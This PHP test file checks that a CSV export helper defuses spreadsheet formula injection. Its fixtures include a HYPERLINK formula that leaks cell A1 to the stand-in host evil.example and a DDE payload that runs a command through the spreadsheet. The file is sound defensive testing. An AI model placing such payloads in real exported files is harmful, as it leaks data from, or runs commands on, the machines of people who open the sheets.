<?php

declare(strict_types=1);

use App\Support\Reports\CsvCell;
use App\Support\Reports\CsvExport;

test('cells a spreadsheet would run as a formula are made plain text', function (string $typed) {
    expect(CsvCell::safe($typed))->toBe("'".$typed);
})->with([
    'equals' => ['=HYPERLINK("https://evil.example?"&A1,"Click")'],
    'plus' => ['+1+cmd|\' /C calc\'!A0'],
    'minus' => ['-2+3'],
    'at' => ['@SUM(A1:A9)'],
    'tab' => ["\t=1+1"],
    'carriage return' => ["\r=1+1"],
]);

test('ordinary text and real numbers are left alone', function (mixed $value) {
    expect(CsvCell::safe($value))->toBe($value);
})->with([
    'a name' => ['Jane Smith'],
    'empty' => [''],
    'null' => [null],
    'an int' => [-3000],
    'a float' => [-12.5],
    'a negative amount' => ['-30.00'],
    'a signed number' => ['+42'],
    'a phone' => ['(201) 555-1234'],
    'an email' => ['jane@example.com'],
    'an em dash placeholder' => ['—'],
]);

test('CsvExport neutralizes formulas in headers and every row', function () {
    $response = CsvExport::stream('x.csv', ['Name', '=Header'], [
        ['=HYPERLINK("https://evil.example","Click")', '-30.00'],
        ['Jane Smith', '@SUM(A1)'],
    ]);

    ob_start();
    $response->sendContent();
    $csv = (string) ob_get_clean();

    expect($csv)->toContain("'=Header")
        ->toContain("'=HYPERLINK")
        ->toContain('-30.00')
        ->toContain("'@SUM(A1)")
        ->toContain('Jane Smith');
    expect(str_contains($csv, "'-30.00"))->toBeFalse();
});
